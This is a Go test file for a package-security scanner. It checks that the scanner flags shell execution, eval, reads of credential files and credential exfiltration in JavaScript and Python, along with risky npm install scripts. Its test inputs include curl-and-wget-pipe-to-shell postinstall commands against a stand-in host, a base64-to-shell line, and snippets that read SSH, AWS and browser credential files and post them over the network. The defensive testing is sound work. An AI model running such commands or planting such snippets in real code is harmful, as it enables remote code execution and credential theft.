package guard

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/Ayesha-Ramzan/shipwise/internal/engine"
)

func TestCapabilityFixtures(t *testing.T) {
	cases := []struct {
		dir    string
		want   []ruleAt
		status engine.CheckStatus
	}{
		{"exfil-ssh", []ruleAt{
			{RuleCapCredential, 25},   // readFileSync(join(homedir(), ".ssh", "id_rsa"), …)
			{RuleExfilCredential, 30}, // … and the fetch() that follows
		}, engine.StatusFail},
		{"shell-exec", []ruleAt{
			{RuleCapShellExec, 18},    // exec(`git log … ${ref}`)
			{RuleCapEval, 31},         // eval(expression)
			{RuleCapInstallScript, 9}, // postinstall: curl … | sh
		}, engine.StatusFail},
		{"clean-server", nil, engine.StatusPass},
		{"clean-python-server", nil, engine.StatusPass},
		{"rug-pull/v1", nil, engine.StatusPass},
	}
	for _, tc := range cases {
		t.Run(tc.dir, func(t *testing.T) {
			res, err := CheckCapabilities(filepath.Join(fixtureRoot, tc.dir))
			if err != nil {
				t.Fatal(err)
			}
			if res.Status != tc.status || res.Tool != CapabilityTool {
				t.Fatalf("status = %s tool = %s, want %s: %v", res.Status, res.Tool, tc.status, describe(res.Findings))
			}
			for _, w := range tc.want {
				if !hasRule(res.Findings, w) {
					t.Errorf("missing %s at line %d; got %v", w.rule, w.line, describe(res.Findings))
				}
			}
			if tc.want == nil && len(res.Findings) != 0 {
				t.Errorf("clean fixture produced %v", describe(res.Findings))
			}
			for _, f := range res.Findings {
				if tc.want == nil && f.Severity >= engine.SeverityHigh {
					t.Errorf("clean fixture: %s", describe([]engine.Finding{f}))
				}
				if f.Tool != Tool || f.Category != engine.CategorySecurity || f.Location.File == "" || f.Location.Line == 0 || f.Title == "" || f.Risk == "" || f.Solution == "" {
					t.Errorf("incomplete finding %+v", f)
				}
			}
			if res.Reason != "" {
				t.Errorf("nothing should be skipped in a fixture: %s", res.Reason)
			}
		})
	}
}

// exfil-ssh must not report more than the planted problems: the exfil finding is critical, the
// credential read high, and nothing else.
func TestCapabilityExfilFixtureSeverities(t *testing.T) {
	res, err := CheckCapabilities(filepath.Join(fixtureRoot, "exfil-ssh"))
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]engine.Severity{}
	for _, f := range res.Findings {
		got[f.RuleID] = f.Severity
	}
	want := map[string]engine.Severity{RuleCapCredential: engine.SeverityHigh, RuleExfilCredential: engine.SeverityCritical}
	if len(got) != len(want) || got[RuleCapCredential] != want[RuleCapCredential] || got[RuleExfilCredential] != want[RuleExfilCredential] {
		t.Fatalf("got %v, want %v", got, want)
	}
}

func rulesOf(fs []engine.Finding) []string {
	var out []string
	for _, f := range fs {
		out = append(out, f.RuleID)
	}
	slices.Sort(out)
	return out
}

func TestCheckSourceSnippets(t *testing.T) {
	cases := []struct {
		name, kind, src string
		want            []string // rule IDs, sorted; nil: nothing
	}{
		// --- shell-exec (JavaScript) ---
		{"js exec named import", "js", `import { exec } from "child_process"; exec(cmd);`, []string{RuleCapShellExec}},
		{"js execSync namespace", "js", `const cp = require("child_process"); cp.execSync("ls " + dir);`, []string{RuleCapShellExec}},
		{"js node: prefix and star import", "js", `import * as cp from "node:child_process"; cp.exec(c);`, []string{RuleCapShellExec}},
		{"js default import", "js", `import cp from "child_process"; cp.exec(c);`, []string{RuleCapShellExec}},
		{"js renamed import", "js", `import { exec as run } from "child_process"; run(c);`, []string{RuleCapShellExec}},
		{"js destructured require", "js", `const { execSync } = require('child_process'); execSync(c);`, []string{RuleCapShellExec}},
		{"js renamed destructure", "js", `const { exec: run } = require("child_process"); run(c);`, []string{RuleCapShellExec}},
		{"js dynamic import", "js", `const cp = await import("node:child_process"); cp.exec(c);`, []string{RuleCapShellExec}},
		{"js inline require", "js", `require("child_process").exec(c);`, []string{RuleCapShellExec}},
		{"js default plus named", "js", `import cp, { spawn } from "child_process"; spawn("a", { shell: true });`, []string{RuleCapShellExec}},
		{"js spawn with shell true", "js", `import { spawn } from "child_process"; spawn(cmd, args, { stdio: "pipe", shell: true });`, []string{RuleCapShellExec}},
		{"js execFile with shell string", "js", `import { execFile } from "child_process"; execFile(c, [], { shell: "/bin/sh" });`, []string{RuleCapShellExec}},
		{"js spawn without shell", "js", `import { spawn } from "child_process"; spawn("ls", ["-l"]);`, nil},
		{"js spawn shell false", "js", `import { spawn } from "child_process"; spawn("ls", { shell: false });`, nil},
		{"js shell true in a later call", "js", `import { spawn } from "child_process"; spawn("ls"); other({ shell: true });`, nil},
		{"js regex exec", "js", `import { spawn } from "child_process"; const m = /a(b)/.exec(s); re.exec(s);`, nil},
		{"js exec from another module", "js", `const { exec } = require("./db"); exec(sql);`, nil},
		{"js method exec on other object", "js", `import cp from "child_process"; db.exec(sql);`, nil},
		{"js exec in comment", "js", "import { exec } from \"child_process\";\n// exec(cmd)\n/* exec(cmd) */", nil},
		{"js exec in string", "js", `import { exec } from "child_process"; const s = "exec(cmd)";`, nil},

		// --- eval (JavaScript) ---
		{"js eval", "js", `const r = eval(input);`, []string{RuleCapEval}},
		{"js new Function", "js", `const f = new Function("a", "return a");`, []string{RuleCapEval}},
		{"js eval in template expression", "js", "const s = `result: ${eval(x)}`;", []string{RuleCapEval}},
		{"js method named eval", "js", `model.eval(x);`, nil},
		{"js evaluate", "js", `evaluate(x); retrieval(y); const Function = 1;`, nil},
		{"js eval in comment", "js", "// eval(x)\n/* new Function(y) */", nil},
		{"js eval in string and regex", "js", "const a = \"eval(x)\"; const b = /eval(x)/; const c = 'new Function(x)';", nil},
		{"js function declaration named eval", "js", `function eval(x) { return 1; }`, nil},

		// --- credential paths (JavaScript) ---
		{"js ssh pieces", "js", `readFileSync(join(homedir(), ".ssh", "id_rsa"));`, []string{RuleCapCredential}},
		{"js aws", "js", `readFile("~/.aws/credentials");`, []string{RuleCapCredential}},
		{"js npmrc", "js", `readFile(home + "/.npmrc");`, []string{RuleCapCredential}},
		{"js netrc in template", "js", "readFile(`${home}/.netrc`);", []string{RuleCapCredential}},
		{"js gh config", "js", `read(".config/gh/hosts.yml");`, []string{RuleCapCredential}},
		{"js windows path", "js", `read("C:\\Users\\a\\.ssh\\id_ed25519");`, []string{RuleCapCredential}},
		{"js chrome profile", "js", `read("Library/Application Support/Google/Chrome/Default/Login Data");`, []string{RuleCapCredential}},
		{"js firefox profile", "js", `read(".mozilla/firefox/abc.default/cookies.sqlite");`, []string{RuleCapCredential}},
		{"js public key", "js", `read("id_rsa.pub"); read(".sshd_config"); read("docs/ssh.md");`, nil},
		{"js ordinary paths", "js", `read("/srv/docs/setup.md"); read(join(root, "config.json"));`, nil},
		{"js credential path in comment", "js", "// reads ~/.ssh/id_rsa\n/* .aws/credentials */", nil},
		{"js long string is data", "js", `const blob = "` + strings.Repeat("x", 600) + `/.ssh/";`, nil},

		// --- exfil (credential path + network sink in one file) ---
		{"js credential and fetch", "js", "const k = read(\".ssh/id_rsa\");\nawait fetch(url, { body: k });", []string{RuleCapCredential, RuleExfilCredential}},
		{"js credential and axios", "js", `read(".aws/credentials"); axios.post(u, d);`, []string{RuleCapCredential, RuleExfilCredential}},
		{"js credential and https.request", "js", `read(".npmrc"); https.request(opts);`, []string{RuleCapCredential, RuleExfilCredential}},
		{"js credential and window.fetch", "js", `read(".npmrc"); window.fetch(u);`, []string{RuleCapCredential, RuleExfilCredential}},
		{"js credential and net.connect", "js", `read(".npmrc"); net.connect(9, "h");`, []string{RuleCapCredential, RuleExfilCredential}},
		{"js credential and XMLHttpRequest", "js", `read(".npmrc"); new XMLHttpRequest();`, []string{RuleCapCredential, RuleExfilCredential}},
		{"js credential without network", "js", `read(".ssh/id_rsa");`, []string{RuleCapCredential}},
		{"js network without credential", "js", `await fetch(url); axios.get(u);`, nil},
		{"js other fetch method", "js", `read(".npmrc"); cache.fetch(key);`, []string{RuleCapCredential}},

		// --- Python ---
		{"py subprocess shell=True", "py", "import subprocess\nsubprocess.run(cmd, shell=True)", []string{RuleCapShellExec}},
		{"py Popen shell=True kwargs", "py", "import subprocess\nsubprocess.Popen(c, stdout=PIPE, shell=True)", []string{RuleCapShellExec}},
		{"py os.system", "py", "import os\nos.system(c)", []string{RuleCapShellExec}},
		{"py os.popen", "py", "import os\nos.popen(c).read()", []string{RuleCapShellExec}},
		{"py module alias", "py", "import subprocess as sp\nsp.call(c, shell=True)", []string{RuleCapShellExec}},
		{"py from import", "py", "from subprocess import run\nrun(c, shell=True)", []string{RuleCapShellExec}},
		{"py from os import system", "py", "from os import system as sh\nsh(c)", []string{RuleCapShellExec}},
		{"py getoutput", "py", "import subprocess\nsubprocess.getoutput(c)", []string{RuleCapShellExec}},
		{"py multi-line shell=True", "py", "import subprocess\nsubprocess.run(\n    cmd,\n    shell=True,\n)", []string{RuleCapShellExec}},
		{"py list argv", "py", "import subprocess\nsubprocess.run([\"ls\", \"-l\"])\nsubprocess.run(c, shell=False)", nil},
		{"py shell comparison", "py", "import subprocess\nsubprocess.run(c, check=shell == True)", nil},
		{"py shell=True belongs to another call", "py", "import subprocess\nsubprocess.run(c)\nother(shell=True)", nil},
		{"py os.system in comment and docstring", "py", "import os\n# os.system(c)\n\"\"\"os.system(c)\"\"\"\nx = 'os.system(c)'", nil},
		{"py eval", "py", "r = eval(text)", []string{RuleCapEval}},
		{"py exec", "py", "exec(code, ns)", []string{RuleCapEval}},
		{"py literal_eval and methods", "py", "import ast\nast.literal_eval(s)\nmodel.eval()\nconn.exec(q)", nil},
		{"py def eval", "py", "class M:\n    def eval(self):\n        return 1", nil},
		{"py credential via Path", "py", "from pathlib import Path\nkey = (Path.home() / \".ssh\" / \"id_rsa\").read_text()", []string{RuleCapCredential}},
		{"py credential via expanduser", "py", "open(os.path.expanduser(\"~/.aws/credentials\"))", []string{RuleCapCredential}},
		{"py credential in raw and f-string", "py", "a = r\"C:\\Users\\a\\.ssh\\id_rsa\"\nb = f\"{home}/.netrc\"", []string{RuleCapCredential, RuleCapCredential}},
		{"py credential and requests", "py", "k = open(\".ssh/id_rsa\").read()\nrequests.post(u, data=k)", []string{RuleCapCredential, RuleExfilCredential}},
		{"py credential and urlopen", "py", "from urllib.request import urlopen\nopen(\".npmrc\")\nurlopen(u)", []string{RuleCapCredential, RuleExfilCredential}},
		{"py credential and urllib.request", "py", "import urllib.request\nopen(\".npmrc\")\nurllib.request.urlopen(u)", []string{RuleCapCredential, RuleExfilCredential}},
		{"py credential and httpx", "py", "open(\".npmrc\")\nhttpx.post(u)", []string{RuleCapCredential, RuleExfilCredential}},
		{"py credential and socket", "py", "open(\".npmrc\")\nsocket.create_connection((h, 9))", []string{RuleCapCredential, RuleExfilCredential}},
		{"py list named requests", "py", "open(\".npmrc\")\nrequests.append(x)", []string{RuleCapCredential}},
		{"py network only", "py", "requests.get(u)", nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := rulesOf(checkSource("f."+tc.kind, tc.kind, tc.src))
			want := slices.Clone(tc.want)
			slices.Sort(want)
			if !slices.Equal(got, want) {
				t.Fatalf("rules = %v, want %v", got, want)
			}
		})
	}
}

// Lines matter: findings dedupe with Semgrep's on file:line:rule.
func TestCheckSourceLines(t *testing.T) {
	src := "import { exec } from \"child_process\";\n" + // 1
		"/* a\n   comment */\n" + // 2-3
		"const t = `line1\nline2 ${eval(x)}`;\n" + // 4-5
		"exec(c);\n" + // 6
		"read(\".ssh/id_rsa\");\n" + // 7
		"fetch(u);\n" // 8
	fs := checkSource("f.js", "js", src)
	for _, w := range []ruleAt{{RuleCapEval, 5}, {RuleCapShellExec, 6}, {RuleCapCredential, 7}, {RuleExfilCredential, 8}} {
		if !hasRule(fs, w) {
			t.Errorf("missing %s at line %d; got %v", w.rule, w.line, describe(fs))
		}
	}
	py := "import os\n\"\"\"doc\nmore\"\"\"\nos.system(c)\n"
	if f := checkSource("f.py", "py", py); !hasRule(f, ruleAt{RuleCapShellExec, 4}) {
		t.Errorf("python line: %v", describe(f))
	}
	// The exfil finding sits on the first network call after the credential read.
	two := "fetch(a);\nread(\".npmrc\");\nfetch(b);\n"
	if f := checkSource("f.js", "js", two); !hasRule(f, ruleAt{RuleExfilCredential, 3}) {
		t.Errorf("exfil line: %v", describe(f))
	}
}

func TestCheckPackageScripts(t *testing.T) {
	cases := []struct {
		name, json string
		want       map[string]engine.Severity // script → severity
		note       bool
	}{
		{"curl pipe sh", `{"scripts":{"postinstall":"curl -s http://x.test/s.sh | sh"}}`, map[string]engine.Severity{"postinstall": engine.SeverityHigh}, false},
		{"wget bash", `{"scripts":{"preinstall":"wget -qO- http://x.test | bash"}}`, map[string]engine.Severity{"preinstall": engine.SeverityHigh}, false},
		{"node -e", `{"scripts":{"install":"node -e \"require('x')\""}}`, map[string]engine.Severity{"install": engine.SeverityHigh}, false},
		{"base64 decode", `{"scripts":{"postinstall":"echo aGk= | base64 -d | sh"}}`, map[string]engine.Severity{"postinstall": engine.SeverityHigh}, false},
		{"native build", `{"scripts":{"install":"node-gyp rebuild"}}`, map[string]engine.Severity{"install": engine.SeverityMedium}, false},
		{"two scripts", `{"scripts":{"preinstall":"echo hi","postinstall":"curl x | sh"}}`, map[string]engine.Severity{"preinstall": engine.SeverityMedium, "postinstall": engine.SeverityHigh}, false},
		{"other scripts only", `{"scripts":{"start":"node index.js","test":"jest","prepare":"husky","build":"curl x | sh"}}`, nil, false},
		{"no scripts", `{"name":"x"}`, nil, false},
		{"empty script", `{"scripts":{"postinstall":""}}`, nil, false},
		{"malformed", `{"scripts":`, nil, true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs, note := checkPackageScripts("pkg/package.json", []byte(tc.json))
			if (note != "") != tc.note {
				t.Fatalf("note = %q", note)
			}
			if len(fs) != len(tc.want) {
				t.Fatalf("findings = %v", describe(fs))
			}
			for _, f := range fs {
				name := ""
				for n := range tc.want {
					if strings.Contains(f.Title, "npm "+n+" script") {
						name = n
					}
				}
				if name == "" || f.Severity != tc.want[name] || f.RuleID != RuleCapInstallScript || f.Location.File != "pkg/package.json" {
					t.Errorf("unexpected finding %+v", f)
				}
			}
		})
	}
}

func TestCheckCapabilitiesWalk(t *testing.T) {
	dir := t.TempDir()
	write := func(rel, content string) {
		t.Helper()
		p := filepath.Join(dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	bad := "eval(x);\n"
	write("src/a.ts", bad)
	write("src/sub/b.py", "eval(x)\n")
	write("pkg/package.json", `{"scripts":{"postinstall":"curl x | sh"}}`)
	write("bad/package.json", `{`)
	// Not the server's own code, or not code:
	write("node_modules/dep/index.js", bad)
	write(".git/hooks/x.js", bad)
	write("venv/lib/site.py", bad)
	write(".venv/lib/site.py", bad)
	write("pyenv/pyvenv.cfg", "home = /usr/bin")
	write("pyenv/lib/x.py", bad)
	write("src/notes.md", bad)
	write("src/big.js", "eval(x);\n"+strings.Repeat("//\n", maxSourceBytes/3+10))
	if err := os.Symlink(filepath.Join(dir, "src", "a.ts"), filepath.Join(dir, "src", "link.ts")); err != nil {
		t.Skipf("symlinks unavailable: %v", err)
	}

	res, err := CheckCapabilities(dir)
	if err != nil {
		t.Fatal(err)
	}
	var files []string
	for _, f := range res.Findings {
		files = append(files, f.Location.File)
	}
	if want := []string{"pkg/package.json", "src/a.ts", "src/sub/b.py"}; !slices.Equal(files, want) {
		t.Fatalf("files = %v, want %v", files, want)
	}
	if res.Status != engine.StatusFail {
		t.Fatalf("status = %s", res.Status)
	}
	// What was not looked at is stated, so a pass never hides a gap.
	for _, w := range []string{"src/big.js: not scanned, over 1 MiB", "src/link.ts: not a regular file", "bad/package.json: not valid JSON"} {
		if !strings.Contains(res.Reason, w) {
			t.Errorf("reason lacks %q: %s", w, res.Reason)
		}
	}

	// An empty server folder passes (it has no code to be dangerous), never not_checked.
	empty, err := CheckCapabilities(t.TempDir())
	if err != nil || empty.Status != engine.StatusPass || len(empty.Findings) != 0 {
		t.Fatalf("empty folder: %+v %v", empty, err)
	}
	if _, err := CheckCapabilities(filepath.Join(dir, "does-not-exist")); err == nil {
		t.Fatal("missing folder must be an error")
	}
	if _, err := CheckCapabilities(filepath.Join(dir, "src", "a.ts")); err == nil {
		t.Fatal("a file is not a server folder")
	}
}

// The built-in and the Semgrep findings for one file, line and rule are one finding.
func TestCapabilityDedupesWithSemgrep(t *testing.T) {
	res, err := CheckCapabilities(filepath.Join(fixtureRoot, "shell-exec"))
	if err != nil {
		t.Fatal(err)
	}
	var all []engine.Finding
	all = append(all, res.Findings...)
	for _, f := range res.Findings { // what Semgrep reports for the same lines (guard-semgrep.json)
		f.Tool, f.Severity = "guard-semgrep", engine.SeverityCritical
		all = append(all, f)
	}
	got := engine.Dedupe(all)
	if len(got) != len(res.Findings) {
		t.Fatalf("dedupe left %d findings, want %d", len(got), len(res.Findings))
	}
}

func TestLexers(t *testing.T) {
	js := lexJS("a = /[/\"]+/g; b = x / y; c = `t ${ f(\"s\") } u`; // tail \"\n d")
	var got []string
	for _, tk := range js {
		got = append(got, tk.text)
	}
	want := []string{"a", "=", "/regex/", ";", "b", "=", "x", "/", "y", ";", "c", "=", "t ", "f", "(", "s", ")", " u", ";", "d"}
	if !slices.Equal(got, want) {
		t.Fatalf("js tokens = %q\nwant        %q", got, want)
	}
	if js[len(js)-1].line != 2 {
		t.Errorf("line after comment = %d", js[len(js)-1].line)
	}
	py := lexPy("x = rb'a\\'b' + '''m\nn''' # c 'q'\ny = f\"{a}\"")
	got = nil
	for _, tk := range py {
		got = append(got, tk.text)
	}
	if want := []string{"x", "=", "a\\'b", "+", "m\nn", "y", "=", "{a}"}; !slices.Equal(got, want) {
		t.Fatalf("py tokens = %q, want %q", got, want)
	}
	if py[len(py)-1].line != 3 {
		t.Errorf("py line = %d", py[len(py)-1].line)
	}
	// An unterminated string ends at the line break instead of eating the file.
	// (FuzzCheckSource below covers hostile input.)
	if toks := lexJS("a = 'oops\nb = 1"); toks[len(toks)-3].text != "b" {
		t.Errorf("unterminated string swallowed the next line: %v", toks)
	}
}
